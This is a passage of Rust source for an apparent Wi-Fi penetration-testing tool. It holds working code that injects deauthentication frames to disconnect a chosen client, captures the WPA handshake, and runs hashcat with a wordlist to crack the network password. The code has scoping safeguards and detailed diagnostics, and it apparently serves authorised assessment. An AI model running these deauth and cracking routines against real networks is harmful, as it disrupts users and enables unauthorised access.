        .map_err(|e| format!("pre-flight listen failed: {e}"))?;
    let found = match survey_from_pcap(&pre) {
        Ok((_, aps, _)) => aps,
        Err(e) => {
            let _ = fs::remove_file(&pre);
            return Err(e);
        }
    };
    let _ = fs::remove_file(&pre);
    if found.iter().any(|a| a.bssid == target) {
        return Ok(());
    }
    let heard: Vec<String> = found.iter().take(4).map(|a| format!("{} ch{}", a.bssid, a.channel)).collect();
    Err(format!(
        "{target} was not heard on channel {chan} during a 4 s listen, so nothing was transmitted. \
         The survey infers a channel from where the radio was tuned, which can be off by one during a \
         hop. Heard instead: {}",
        if heard.is_empty() { "nothing".to_string() } else { heard.join(", ") }
    ))
}

/// Ask for the station to unicast-deauth. Same shape as `action_deauth` on the guest path: the GUI
/// pipes the picked MAC here, an operator types one, and EOF (piped-and-empty, or a closed stdin)
/// means "pick whatever you saw" - which `choose_client` then reports instead of doing silently.
/// Unlike the guest path there is no broadcast option at all: a deauth to the group address takes
/// every client on the BSS including this Mac's own uplink, and this backend has no reason to offer
/// the operator a way to do that by accident.
pub fn client_from_stdin() -> String {
    let mut line = String::new();
    if io::stdin().read_line(&mut line).unwrap_or(0) == 0 {
        return String::new();
    }
    line.trim().to_string()
}

/// What join activity a capture actually contains, so an empty result can be *interpreted* instead
/// of guessed at. Three states look identical in "no hashes" and mean different things:
///   * nothing joined at all            -> the window was too short / the BSS is idle
///   * joins happened, no EAPOL at all  -> either the listen missed a ~50 ms handshake, or the AP
///                                         uses 802.11r fast transition and reassociation carries
///                                         no EAPOL at all. The two are not distinguishable from
///                                         these counts, and the message says so rather than picking
///                                         one - see `explain_join_traffic`.
///   * EAPOL present but no usable pair -> other BSSs, or incomplete M1-M4
#[derive(Debug, PartialEq, Default)]
pub struct JoinTraffic {
    pub eapol: usize,
    pub auth: usize,
    pub reassoc: usize,
}

/// Parse tshark's two-column output (type_subtype, eapol.type) into counts. Pure, because the
/// interpretation below is exactly the kind of conclusion that must not depend on a live radio to
/// be tested.
pub fn parse_join_counts(rows: &str) -> JoinTraffic {
    let mut t = JoinTraffic::default();
    for line in rows.lines() {
        let f: Vec<&str> = line.split('\t').collect();
        if f.len() < 2 {
            continue;
        }
        if !f[1].trim().is_empty() {
            t.eapol += 1;
        }
        match hex_u32(f[0]) {
            Some(0x0b) => t.auth += 1,
            Some(0x02) => t.reassoc += 1,
            _ => {}
        }
    }
    t
}

pub const JOIN_TRAFFIC_FILTER: &str =
    "wlan.fc.type_subtype==0x0b || wlan.fc.type_subtype==0x02 || wlan.fc.type_subtype==0x00 || eapol";

/// The join-traffic filter, scoped to one BSS when a valid BSSID is given. Counting across every BSS
/// on the channel attributes neighbouring networks' joins to the target, which is how a busy channel
/// comes to look like "clients are joining but never handshaking".
pub fn join_traffic_filter(bssid: Option<&str>) -> String {
    match bssid.and_then(normalize_mac) {
        Some(b) => format!("({JOIN_TRAFFIC_FILTER}) && wlan.bssid=={b}"),
        None => JOIN_TRAFFIC_FILTER.to_string(),
    }
}

pub fn join_traffic(pcap: &Path, bssid: Option<&str>) -> Option<JoinTraffic> {
    if !pcap.is_file() {
        return None;
    }
    let targs: Vec<String> = vec![
        "-r".to_string(),
        pcap.display().to_string(),
        "-Y".to_string(),
        join_traffic_filter(bssid),
        "-T".to_string(),
        "fields".to_string(),
        "-e".to_string(),
        "wlan.fc.type_subtype".to_string(),
        "-e".to_string(),
        "eapol.type".to_string(),
    ];
    let (tsv, _, ok) = capped(&PathBuf::from("tshark"), &targs, Duration::from_secs(300));
    if !ok {
        return None;
    }
    Some(parse_join_counts(&tsv))
}

/// Turn join counts into the sentence the operator needs. Deliberately refuses to call FT-protected
/// traffic "hardened" or "failed": on an 802.11r network no passive listen can produce a 4-way
/// handshake, and reporting that as a tool failure would send the operator after the wrong thing.
pub fn explain_join_traffic(t: &JoinTraffic, ft: &FtEvidence) -> String {
    if t.eapol > 0 && t.reassoc == 0 && t.auth == 0 {
        return "EAPOL frames were seen but no association traffic, so any handshake was incomplete \
                in this window - widen --seconds."
            .to_string();
    }
    if t.eapol == 0 && (t.reassoc > 0 || t.auth > 0) {
        // Whether the joins were fast-transition is read off the frames (FTIE tag 55, Mobility Domain
        // tag 54) rather than inferred from the absence of EAPOL. The verdict is graded by how much of
        // the sample was readable, because these are unauthenticated frames on a lossy capture: one
        // FT join is not a property of the AP, and "no FTIE" in a frame whose elements ran past the
        // captured length is not evidence of absence either.
        let pmkid_note = if ft.pmkids > 0 {
            format!("{} PMKID(s) were already offered in this window", ft.pmkids)
        } else {
            "no PMKID was offered in this window".to_string()
        };
        if ft.readable == 0 {
            return format!(
                "{} reassociation and {} auth frames were counted but none had a complete element \
                 list to read, so this window cannot say whether the joins used 802.11r. lock one \
                 channel (--chan N) and widen --seconds: a 4-way handshake lasts about 50 ms, and a \
                 hopping listen spends most of its time elsewhere.",
                t.reassoc, t.auth
            );
        }
        if ft.all_fast_transition() {
            return format!(
                "all {} readable association requests carry a fast-transition element (FTIE/MDID), so \
                 those clients reassociate without a 4-way exchange and a passive capture of them will \
                 not yield a 22000. {} frames is a sample, not a proof about every client on this BSS: \
                 confirm with a longer channel-locked listen. {}.",
                ft.readable, ft.readable, pmkid_note
            );
        }
        if ft.mixed() {
            return format!(
                "{} of {} readable association requests carry a fast-transition element, so this BSS \
                 is mixed: those clients reassociate without a 4-way, but the other {} do run one and \
                 their handshakes are capturable. aim a longer listen at the non-transition clients. {}.",
                ft.ft_frames, ft.readable, ft.readable - ft.ft_frames, pmkid_note
            );
        }
        // The same minimum sample applies to BOTH verdicts. Absence of an FTIE in one readable frame
        // is not proof that the network does not fast-transition: one frame is what an attacker can
        // forge and what a lossy window can lose, and the sentence below sends the operator to widen
        // a listen on the strength of it.
        if ft.ft_frames > 0 || ft.readable < ft.joins() || ft.readable < 2 {
            // partial evidence: too few readable frames to call it, or some joins unreadable
            return format!(
                "{} of {} association requests were readable and {} carried a fast-transition element, \
                 which is too thin a sample to attribute to the BSS. widen --seconds on one locked \
                 channel before concluding either way. {}.",
                ft.readable, ft.joins(), ft.ft_frames, pmkid_note
            );
        }
        return format!(
            "clients joined ({} reassociation, {} auth) and no fast-transition element appeared in any \
             of the {} readable requests, so 802.11r is not the reason no 4-way handshake appeared - \
             the handshake happened and this listen missed it. lock one channel (--chan N) and widen \
             --seconds.",
            t.reassoc, t.auth, ft.readable
        );
    }
    if t.eapol == 0 && t.reassoc == 0 && t.auth == 0 {
        return "no join activity of any kind was heard in this window: the BSS was idle, or the \
                channel estimate put us somewhere else. Re-survey wide (--chan 0) and widen --seconds."
            .to_string();
    }
    format!(
        "{} EAPOL, {} reassociation and {} auth frames were heard, so joins are happening with \
         handshakes - none completed for the pinned target in this window.",
        t.eapol, t.reassoc, t.auth
    )
}

/// Native menu 1 = PASSIVE harvest. Listen on the target's channel and convert whatever EAPOL
/// traffic occurs naturally; transmit nothing.
///
/// Why this exists instead of the guest's PMKID action: getting a PMKID means injecting an
/// Association Request carrying an RSNXE/PMKID KDE, and that frame is not verified on this card - a
/// wrong KDE fails SILENTLY (the AP never emits one, indistinguishable from a hardened network), so
/// shipping it would corrupt the verdict. A long passive listen is strictly weaker but honest, and on
/// a network with many clients roaming (this one: 21 stations on a mesh that moves clients between
/// bands within minutes) it often collects a real handshake anyway, at zero cost to anyone else.
/// It is also the right tool when a deauth-driven capture misses the rejoin because the client roamed
/// onto a BSS or channel the follow-up listen did not cover.
fn passive_harvest(t: &Tools, cfg: &Cfg, target: &str, work: &Path, country: &str) -> i32 {
    println!("  passive harvest on ch {} for {}s - listening only, nothing is transmitted", cfg.chan, cfg.secs);
    println!("  (on a mesh, clients roam: a longer window is usually more effective than a deauth)");
    let raw = work.join("harvest.pcap");
    let stats = match capture(t, Some(cfg.chan), cfg.secs, country, &raw) {
        Ok(st) => st,
        Err(e) => {
            println!("  {e}");
            return 1;
        }
    };
    println!("  {}", stats.summary_line());
    let (hashes, conv) = to_22000(&[&raw], work);
    let scoped = scope_22000(&hashes, target);
    let total = hashes.lines().filter(|l| l.starts_with("WPA*")).count();
    for k in ["EAPOL M1 messages", "EAPOL M2 messages", "EAPOL pairs written", "PMKID"] {
        if let Some(l) = conv.lines().find(|l| l.starts_with(k)) {
            println!("       {}", l.trim());
        }
    }
    println!("  digests for the pinned target: {} (of {total} captured)", scoped.len());
    if scoped.is_empty() {
        println!("       no hash. nothing was transmitted, so this is not by itself evidence of a");
        println!("       hardened network. what the window contained:");
        match join_traffic(&raw, Some(target)) {
            Some(t) => {
                println!(
                    "       {} EAPOL / {} reassociation / {} auth frames, counted over the {} frames \
                     that passed the radio's FCS check ({} were dropped as corrupt)",
                    t.eapol, t.reassoc, t.auth,
                    stats.frames.saturating_sub(stats.dropped), stats.dropped
                );
                let ft = ft_evidence(&raw, Some(target));
                println!("       {}", explain_join_traffic(&t, &ft));
            }
            None => println!("       (could not decode the capture to explain the empty result)"),
        }
        return 1;
    }
    let stamp = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs().to_string())
        .unwrap_or_default();
    let dest = cfg.out.join(format!("hash.{stamp}.native-passive.22000"));
    if let Err(e) = write_secure(&dest, format!("{}\n", scoped.join("\n")).as_bytes()) {
        println!("  cannot write the hash file: {e}");
        return 2;
    }
    println!("       wrote {} (0600)", dest.display());
    if cfg.keep_raw {
        let name = format!("native-raw.{stamp}.harvest.pcap");
        if let Ok(b) = fs::read(&raw) {
            let d = cfg.out.join(name);
            let _ = write_secure(&d, &b);
            println!("       warning: kept channel-locked raw capture: {}", d.display());
        }
    }
    0
}

/// Menu 2 on the guest = unicast deauth then capture the reconnect. Native equivalent, recording
/// during transmission and then listening on, because the rejoin often outlives the inject run.
fn native_handshake(
    t: &Tools,
    cfg: &Cfg,
    target: &str,
    clients: &[String],
    work: &Path,
    country: &str,
    ask: fn() -> String,
) -> i32 {
    // The station arrives from the caller's input channel - STDIN in production, exactly as the
    // guest path receives it. There is deliberately no --client flag: two ways to say the same
    // thing is two ways to disagree. `ask` is a parameter so the end-to-end test can drive `run_with`
    // without this process blocking on a terminal.
    println!("  stations seen on the target:");
    for c in clients.iter().take(8) {
        println!("       {c}");
    }
    print!("  unicast client MAC [Enter = first above]: ");
    let _ = io::stdout().flush();
    let pick = ask();
    let client = match choose_client(&pick, clients) {
        Ok(ClientPick::Chosen(c, implied)) => {
            if implied {
                println!("  none chosen; using the first station seen on the target: {c}");
            }
            c
        }
        Ok(ClientPick::NoneObserved) => {
            println!("  no client seen for {target} in the survey window - widen --seconds, or the");
            println!("  station is asleep. without a client MAC there is nothing to unicast-deauth.");
            return 1;
        }
        Ok(ClientPick::NotOnTarget(c)) => {
            println!("  {c} was not observed on {target} in this survey window.");
            println!("  stations seen: {}", if clients.is_empty() { "none".into() } else { clients.join(", ") });
            println!("  refusing to transmit against an address that is not on the target BSS.");
            return 2;
        }
        Err(e) => {
            println!("  {e}");
            return 2;
        }
    };
    let (Some(ap), Some(cl)) = (parse_mac6(target), parse_mac6(&client)) else {
        println!("  refusing to build frames from a malformed address");
        return 2;
    };
    // Do not transmit on an inferred channel. The survey's channel comes from where the RADIO was
    // tuned during a hop, and this tshark has no usable in-frame channel field (`wlan.fixed.channel`
    // reports 13 for an AP beaconing on ch5), so it can be off by one. Deauthing on a channel the AP
    // is not on is indistinguishable from "the AP ignored my frames" - a false negative about the
    // target's security posture, which is the one thing this tool exists to get right.
    if let Err(e) = preflight_channel(t, cfg.chan, target, country, work) {
        println!("  {e}");
        return 1;
    }
    println!("  injecting 4 deauths (300 ms apart) at {client} on {target}, recording while transmitting");
    println!("  warning: this disconnects that client; if it is this machine, the connection drops briefly");
    let frames: Vec<Vec<u8>> = (0..4).map(|i| deauth_frame(cl, ap, i)).collect();
    let fp = work.join("deauth.pcap");
    if let Err(e) = fs::write(&fp, write_pcap(&frames)) {
        println!("  cannot write the frame file: {e}");
        return 2;
    }
    // self-check: our writer must round-trip to exactly the bytes we meant to send
    let back = read_pcap(&fs::read(&fp).unwrap_or_default());
    if back.len() != 4 || back.iter().any(|f| f.len() != 26) {
        println!("  the frame file did not round-trip ({} frames) - refusing to transmit", back.len());
        return 2;
    }
    let inj = work.join("inject-rx.pcap");
    match inject_record(t, cfg.chan, country, &fp, frames.len(), 300, &inj) {
        Ok(o) => {
            match parse_tx_ack(&o) {
                Some((sent, acked)) => println!(
                    "       sent {sent} frames, {acked} acknowledged by the hardware's tx status",
                ),
                None => println!("       tx status not reported by the driver"),
            }
            println!("       (0 acked is expected: mt76x2u reports no tx status ack without a");
            println!("        station entry. judge by the effect in the capture, not by that count.)");
        }
        Err(e) => {
            println!("  {e}");
            return 1;
        }
    }
    // Listen for the rejoin across BOTH bands, not just the channel we transmitted on. Observed on
    // the live run: the target is one BSS of a multi-node mesh (same OUI, several BSSIDs across 2.4
    // and 5 GHz), and a deauthed client frequently reassociates somewhere else. Locking the follow-up
    // to the inject channel silently misses exactly the frames we are trying to catch.
    // Stage 1: stay on the target channel. A deauthed client usually rejoins the SAME BSS, and a
    // 4-way handshake lasts about 50 ms, so time on the right channel beats coverage: a hopping
    // listen was measured to miss joins that a locked one decoded.
    let join = work.join("rejoin.pcap");
    let mut listen = RadioStats::default();
    if let Ok(st) = capture(t, Some(cfg.chan), 15, country, &join) {
        println!("       {}", st.summary_line());
        listen = st;
    }
    let (mut hashes, mut conv) = to_22000(&[&inj, &join], work);
    let mut scoped = scope_22000(&hashes, target);

    // Stage 2: only if stage 1 came up empty, hop both bands in case the client roamed to a sibling
    // BSS - which it does on this mesh, and which a locked listen cannot see.
    let roam = work.join("roam.pcap");
    if scoped.is_empty() {
        println!("       no handshake on ch{}; listening across both bands in case it roamed", cfg.chan);
        if let Ok(st) = capture(t, None, 20, country, &roam) {
            println!("       {}", st.summary_line());
            listen.frames += st.frames;
            listen.bad_fcs += st.bad_fcs;
            listen.dropped += st.dropped;
            listen.legacy += st.legacy;
            listen.ht += st.ht;
            listen.vht += st.vht;
            listen.he += st.he;
        }
        if roam.is_file() {
            let (h2, c2) = to_22000(&[&inj, &join, &roam], work);
            let s2 = scope_22000(&h2, target);
            if s2.len() > scoped.len() {
                hashes = h2;
                conv = c2;
                scoped = s2;
            }
        }
    }

    // More input is not always better here. hcxpcapngtool pairs M1/M2 by ANONSE, so extra M1s from
    // later traffic can leave it with "not enough EAPOL M1 frames" and zero hashes from a set that
    // did contain a complete handshake in one file. Observed while building the replay test: inj+live
    // produced nothing where inj+join produced a pair. So retry with the inject window alone.
    if scoped.is_empty() {
        let (solo, _) = to_22000(&[&inj], work);
        let s2 = scope_22000(&solo, target);
        if !s2.is_empty() {
            println!("       (the combined capture paired to nothing; the inject window alone did)");
            scoped = s2;
        }
    }
    let total = hashes.lines().filter(|l| l.starts_with("WPA*")).count();
    println!("  digests for the pinned target: {} (of {total} captured)", scoped.len());
    for k in ["EAPOL M1 messages", "EAPOL M2 messages", "EAPOL pairs written", "PMKID"] {
        if let Some(l) = conv.lines().find(|l| l.starts_with(k)) {
            println!("       {}", l.trim());
        }
    }
    if scoped.is_empty() {
        // "no hash" has several causes that look identical and imply opposite things. Classify from
        // what the follow-up capture actually contains instead of guessing on the operator's screen:
        // an ignored deauth is a security finding, a roamed client is a tooling limitation.
        let mut stas: Vec<(String, String)> = Vec::new();
        let mut target_heard = false;
        for p in [&join, &inj, &roam] {
            if let Ok((_, aps, more)) = survey_from_pcap(p) {
                target_heard |= aps.iter().any(|a| a.bssid == target);
                for e in more {
                    if !stas.contains(&e) {
                        stas.push(e);
                    }
                }
            }
        }
        let reason = classify_empty(target, &client, &stas, target_heard);
        println!("       {}", explain_empty(&reason, target, &client, &listen));
        return 1;
    }
    let stamp = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs().to_string())
        .unwrap_or_default();
    let dest = cfg.out.join(format!("hash.{stamp}.native-handshake.22000"));
    if let Err(e) = write_secure(&dest, format!("{}\n", scoped.join("\n")).as_bytes()) {
        println!("  cannot write the hash file: {e}");
        return 2;
    }
    println!("       wrote {} (0600)", dest.display());
    if cfg.keep_raw {
        for p in [&inj, &join] {
            let name = p.file_name().and_then(|s| s.to_str()).unwrap_or("pcap");
            let d = cfg.out.join(format!("native-raw.{stamp}.{name}"));
            if let Ok(b) = fs::read(p) {
                let _ = write_secure(&d, &b);
                println!("       warning: kept channel-locked raw capture: {}", d.display());
            }
        }
    }
    0
}

/// Menu 3 = crack on this machine. This is the reason the native path is worth having: hashcat's
/// Metal backend lives on the Mac and does not reach a UTM guest.
fn native_crack(cfg: &Cfg, target: &str) -> i32 {
    let Some(hash) = newest(&cfg.out, "22000") else {
        println!("  no .22000 in {} - capture a handshake first", cfg.out.display());
        return 1;
    };
    // Same client-side re-scope the remote crack does: the out dir can hold hashes for OTHER BSSIDs,
    // and a crack must never run against a network the operator did not select.
    let text = fs::read_to_string(&hash).unwrap_or_default();
    let scoped = scope_22000(&text, target);
    if scoped.is_empty() {
        println!("  {} holds no hash for {target} - capture one for THIS target first", hash.display());
        return 1;
    }
    println!("  newest capture: {} ({} hash(es) scoped to {target})", hash.display(), scoped.len());
    if cfg.wordlist.is_empty() {
        println!("  no --wordlist given; nothing to try");
        return 2;
    }
    if !Path::new(&cfg.wordlist).is_file() {
        println!("  wordlist not found: {}", cfg.wordlist);
        return 2;
    }
    let work = match make_work(&cfg.out) {
        Ok(w) => w,
        Err(e) => {
            println!("  cannot create a private work dir: {e}");
            return 2;
        }
    };
    let pinned = work.join("scope.22000");
    if let Err(e) = write_secure(&pinned, format!("{}\n", scoped.join("\n")).as_bytes()) {
        println!("  cannot write the scoped hash: {e}");
        let _ = fs::remove_dir_all(&work);
        return 2;
    }
    println!("  hashcat -m 22000 -a 0 {} {}", pinned.display(), cfg.wordlist);
    let code = Command::new("hashcat")
        .args(["-m", "22000", "-a", "0", &pinned.display().to_string(), &cfg.wordlist, "--restore-disable"])
        .status()
        .map(|s| s.code().unwrap_or(1))
        .unwrap_or(1);
    let _ = fs::remove_dir_all(&work);
    code
}

// ----------------------------------------------------------------- empty-result diagnosis

/// Why a transmit job produced frames but no scoped hash. These look IDENTICAL in the log and mean
/// completely different things - one is "your deauth was ignored, the AP may be hardened", the others
/// are "your deauth worked and this tool cannot see the consequence". Getting them wrong previously
/// produced a false security conclusion, so the distinction is a result, not a nicety.
#[derive(Debug, PartialEq)]
pub enum EmptyReason {
    /// the client is still passing data to the target: the frames had no observable effect
    StillAssociated,
    /// the client reassociated to a BSSID we CAN hear: aim the next run at it
    Roamed(String),
    /// neither the client nor the target appear: it moved somewhere this radio will not tune
    ClientUnheard,
    /// the target itself vanished from the follow-up capture (channel switch / DFS move)
    TargetGone,
}

/// Classify from the follow-up capture. `stas` is (client_mac, bssid) as decoded from it, and
/// `target_heard` says the target BSS was seen there at all.
pub fn classify_empty(target: &str, client: &str, stas: &[(String, String)], target_heard: bool) -> EmptyReason {
    let on_target = stas.iter().any(|(c, b)| c == client && b == target);
    if on_target {
        return EmptyReason::StillAssociated;
    }
    if let Some((_, b)) = stas.iter().find(|(c, _)| c == client) {
        return EmptyReason::Roamed(b.clone());
    }
    if target_heard {
        EmptyReason::ClientUnheard
    } else {
        EmptyReason::TargetGone
    }
}

pub fn explain_empty(r: &EmptyReason, target: &str, client: &str, stats: &RadioStats) -> String {
    match r {
        EmptyReason::StillAssociated => format!(
            "{client} was still sending to {target} after the deauths, so this listen proves it \
             stayed associated. Two causes fit and this run cannot separate them: our frames did not \
             reach the AP, or the station discards an unauthenticated deauth. mt76x2u gives no \
             tx-status ACK for a frame sent without a station entry, so 0 acked is not evidence \
             either way. The AP's PMF setting is the first thing to rule out - see the RSN caps \
             printed above; with mfpr=false the second cause is not available to it."),
        EmptyReason::Roamed(b) => format!(
            "{client} left {target}, so the deauth took effect, and reassociated to {b}, which this \
             tool can hear. the handshake is on that bssid, so the scope filter correctly dropped it. \
             re-run with --bssid {b} to capture it; on a mesh, pinning one bssid loses handshakes to \
             roaming."),
        EmptyReason::ClientUnheard => {
            if stats.decoded_high_rate() {
                format!(
                    "{client} is no longer visible on {target}, and it was not seen anywhere in the \
                     follow-up capture either, so it most likely reassociated on a channel this listen \
                     did not cover. a wider follow-up listen, or a target that does not roam, is the \
                     next step."
                )
            } else {
                format!(
                    "{client} was not seen again on {target}, but of the {} frames this capture took, \
                     {} survived as HT or above, and unicast data is exactly what goes missing: this \
                     card demodulates up to VHT80, so a client linked at 802.11ax or 160 MHz is not \
                     audible to it in the least. absence here is weak evidence: the client may have \
                     stayed associated and simply been inaudible. treat this run as inconclusive \
                     rather than as a roam.",
                    stats.frames,
                    stats.ht + stats.vht + stats.he
                )
            }
        }
        EmptyReason::TargetGone => format!(
            "{target} itself was absent from the follow-up capture: the BSS changed channel or moved \
             to a radar channel. Re-survey and re-aim; the previous lock is no longer where it lives."),
    }
}

/// What the radio reported about its own reception, from uwifi's per-channel summary.
///
/// This exists because "no EAPOL was seen" is ambiguous, and the ambiguity is not academic: measured
/// on this card, a 12 s two-band listen decoded 150 frames of which 44 had a bad FCS and EVERY one
/// was legacy-rate - zero HT/VHT. Management frames (beacons, auth, reassociation) are sent at robust
/// low rates and decode reliably; unicast EAPOL rides high-rate data and is frequently missed. So an
/// empty harvest on such a capture is weak evidence about the network and strong evidence about the
/// receiver. Reporting the numbers lets the reader tell those apart.
#[derive(Debug, Clone, Copy, PartialEq, Default)]
pub struct RadioStats {
    pub frames: u64,
    pub bad_fcs: u64,
    pub legacy: u64,
    pub ht: u64,
    pub vht: u64,
    pub he: u64,
    /// Frames removed from the pcap before anything counted or converted them, because the radio had
    /// already decided their bits were wrong.
    pub dropped: u64,
}

impl RadioStats {
    /// High-rate frames are what unicast EAPOL travels on. If none were decoded, absence of EAPOL
    /// says nothing about the network.
    pub fn decoded_high_rate(&self) -> bool {
        self.ht + self.vht + self.he > 0
    }

    pub fn bad_fcs_percent(&self) -> f64 {
        if self.frames == 0 {
            0.0
        } else {
            self.bad_fcs as f64 * 100.0 / self.frames as f64
        }
    }

    /// One line, so the operator can see reception quality next to the result it qualifies. The
    /// discard count is stated because it is the difference between a quiet network and a noisy
    /// radio: corrupt frames decode into plausible beacons, auths and EAPOLs.
    pub fn summary_line(&self) -> String {
        // The radio's own count and the number of frames we actually removed are two different
        // measurements, and they are printed as two. When they differ, something between the driver
        // and the file dropped or kept frames, and that is worth seeing rather than averaging away.
        let corrupt = if self.dropped == self.bad_fcs {
            format!("{} flagged corrupt ({:.0}%) and removed", self.bad_fcs, self.bad_fcs_percent())
        } else {
            format!(
                "{} flagged corrupt ({:.0}%), {} of them removed",
                self.bad_fcs,
                self.bad_fcs_percent(),
                self.dropped
            )
        };
        let mut s = format!(
            "radio: {} frames, {}, {} usable; legacy {} / HT {} / VHT {} / HE {}",
            self.frames,
            corrupt,
            self.frames.saturating_sub(self.dropped),
            self.legacy,
            self.ht,
            self.vht,
            self.he
        );
        if self.frames > 0 && !self.decoded_high_rate() {
            s.push_str(
                " - no frame at a high rate survived, and an EAPOL M1 comes down from the AP at \
                 exactly such a rate, so an empty result here describes this reception, not the \
                 network",
            );
        }
        s
    }
}

/// Parse uwifi's summary table. Rows are nine whitespace-separated numbers
/// (channel freq frames badFCS legacy HT VHT HE bytes) and the run ends with
/// `total: N frames, M bad FCS in Ss`. Anything unrecognised is ignored rather than guessed.
pub fn parse_uwifi_summary(text: &str) -> RadioStats {
    let mut st = RadioStats::default();
    for line in text.lines() {
        let t = line.trim();
        if let Some(rest) = t.strip_prefix("total:") {
            let n: Vec<&str> = rest.split_whitespace().collect();
            if n.len() >= 4 {
                st.frames = n[0].parse().unwrap_or(0);
                st.bad_fcs = n[2].parse().unwrap_or(0);
            }
            continue;
        }
        let f: Vec<&str> = t.split_whitespace().collect();
        if f.len() == 9 && f.iter().all(|x| x.parse::<u64>().is_ok()) {
            st.legacy += f[4].parse().unwrap_or(0);
            st.ht += f[5].parse().unwrap_or(0);
            st.vht += f[6].parse().unwrap_or(0);
            st.he += f[7].parse().unwrap_or(0);
        }
    }
    st
}

// ----------------------------------------------------------------- advertised channel

/// Split a pcap record into its linktype and frames. Accepts both classic 802.11 (105) and radiotap
/// (127) because uwifi writes radiotap while the frames we craft for `inject` are plain 802.11.
pub fn read_pcap_any(b: &[u8]) -> Option<(u32, Vec<Vec<u8>>)> {
    if b.len() < 24 {
        return None;
    }
    let be = b[0..4] == [0xa1, 0xb2, 0xc3, 0xd4];
    if !be && b[0..4] != [0xd4, 0xc3, 0xb2, 0xa1] {
        return None;
    }
    let n32 = |x: &[u8]| -> u32 {
        if be { u32::from_be_bytes([x[0], x[1], x[2], x[3]]) } else { u32::from_le_bytes([x[0], x[1], x[2], x[3]]) }
    };
    let linktype = n32(&b[20..24]);
    let mut out = Vec::new();
    let mut i = 24usize;
    while i + 16 <= b.len() {
        let incl = n32(&b[i + 8..i + 12]) as usize;
        if incl == 0 || incl > 65535 || i + 16 + incl > b.len() {
            break;
        }
        out.push(b[i + 16..i + 16 + incl].to_vec());
        i += 16 + incl;
    }
    Some((linktype, out))
}

/// Offset of the radiotap Flags byte inside a captured frame, or None when the header carries no
/// Flags field.
///
/// The present bitmap is a CHAIN: bit 31 of a word means another u32 of bits follows it immediately,
/// and the fields begin only after the whole chain. That is how Kismet carries its radiotap namespace,
/// and it is what this driver writes - its frames start with three present words (0xa000402e,
/// 0xa0000820, 0x00000820), so Flags lives at offset 16 here rather than at the textbook 8. Reading
/// the first word alone lands inside the bitmap and finds no bad-FCS bit set in a file where tshark
/// counts hundreds, which is precisely the failure this function exists to avoid.
pub fn radiotap_flags_off(pkt: &[u8]) -> Option<usize> {
    if pkt.len() < 8 || pkt[0] != 0 {
        return None;
    }
    let itlen = u16::from_le_bytes([pkt[2], pkt[3]]) as usize;
    if itlen < 8 || itlen > pkt.len() {
        return None;
    }
    let word = |o: usize| -> Option<u32> {
        if o + 4 > itlen || o + 4 > pkt.len() {
            return None;
        }
        Some(u32::from_le_bytes([pkt[o], pkt[o + 1], pkt[o + 2], pkt[o + 3]]))
    };
    let first = word(4)?;
    if first & 0x2 == 0 {
        return None; // no Flags field to consult
    }
    let mut off = 4usize;
    loop {
        let w = word(off)?;
        off += 4;
        if w & 0x8000_0000 == 0 {
            break;
        }
    }
    // Only bit 0 (TSFT, 8 bytes, 8-byte aligned) can precede Flags in the first word.
    if first & 0x1 != 0 {
        if off % 8 != 0 {
            off += 8 - off % 8;
        }
        off += 8;
    }
    if off + 1 > itlen {
        return None;
    }
    Some(off)
}

/// Rewrite a radiotap pcap without the frames the radio itself marked as received with a bad FCS.
/// Everything else is copied byte for byte - the linktype, the per-record timestamps and the frames
/// themselves - so this cannot change what a later tool sees apart from removing known-garbage rows.
/// Returns (bytes, kept, dropped); None when the file is not a radiotap pcap (our crafted frame files
/// are linktype 105 and carry no flags to consult).
pub fn strip_corrupt_frames(b: &[u8]) -> Option<(Vec<u8>, usize, usize)> {
    let be = b.get(0..4)? == [0xa1, 0xb2, 0xc3, 0xd4];
    if !be && b.get(0..4)? != [0xd4, 0xc3, 0xb2, 0xa1] {
        return None;
    }
    let n32 = |x: &[u8]| -> u32 {
        if be { u32::from_be_bytes([x[0], x[1], x[2], x[3]]) } else { u32::from_le_bytes([x[0], x[1], x[2], x[3]]) }
    };
    if n32(&b[20..24]) != 127 {
        return None;
    }
    let mut o: Vec<u8> = b[0..24].to_vec();
    let (mut kept, mut dropped, mut i) = (0usize, 0usize, 24usize);
    while i + 16 <= b.len() {
        let incl = n32(&b[i + 8..i + 12]) as usize;
        if incl == 0 || incl > 65535 || i + 16 + incl > b.len() {
            break; // truncated tail: keep what we have rather than invent frames
        }
        let rec = &b[i..i + 16 + incl];
        if frame_is_corrupt(&b[i + 16..i + 16 + incl]) {
            dropped += 1;
        } else {
            o.extend_from_slice(rec);
            kept += 1;
        }
        i += 16 + incl;
    }
    Some((o, kept, dropped))
}

/// True when the driver flagged this frame's FCS as wrong. Bit 6 of the radiotap Flags field.
pub fn frame_is_corrupt(pkt: &[u8]) -> bool {
    match radiotap_flags_off(pkt) {
        Some(o) => pkt[o] & 0x40 != 0,
        None => false,
    }
}

/// Replace a capture with its corrupt-frame-free copy, reporting how many frames went. A rewrite
/// failure is not fatal: the original file is still usable, just noisier.
fn sanitize_pcap(path: &Path) -> usize {
    let Ok(bytes) = fs::read(path) else { return 0 };
    let Some((clean, _kept, dropped)) = strip_corrupt_frames(&bytes) else { return 0 };
    if dropped == 0 {
        return 0;
    }
    let tmp = path.with_extension("pcap.tmp");
    if fs::write(&tmp, &clean).is_err() {
        return 0;
    }
    match fs::rename(&tmp, path) {
        Ok(_) => dropped,
        Err(_) => {
            let _ = fs::remove_file(&tmp);
            0
        }
    }
}

/// Strip the radiotap header, whose own length field is the only reliable way past it.
pub fn strip_radiotap(pkt: &[u8]) -> Option<&[u8]> {
    if pkt.len() < 8 || pkt[0] != 0 {
        return None;
    }
    let len = u16::from_le_bytes([pkt[2], pkt[3]]) as usize;
    if len < 8 || len > pkt.len() {
        return None;
    }
    Some(&pkt[len..])
}

/// The channel a beacon or probe response *advertises for itself*, read from the frame body rather
/// than inferred from where our radio happened to be tuned.
///
/// This matters more than it looks. radiotap reports the receiver's tuning, so during a hop one BSS
/// is heard on several adjacent frequencies, and with HT40 the tuning is the centre frequency, not
/// the primary channel. Transmitting a deauth on the centre frequency of a 40 MHz BSS whose primary
/// is elsewhere means the AP never hears it - and "still associated" then looks like a hardened
/// network. Measured on this network: the same AP was estimated at ch5, ch7, ch4 and ch6 across four
/// surveys, so the estimate alone is not good enough to aim a transmission at.
///
/// Tag 3 (DS Parameter Set) carries the channel on 2.4 GHz; tag 61 (HT Operation) carries the primary
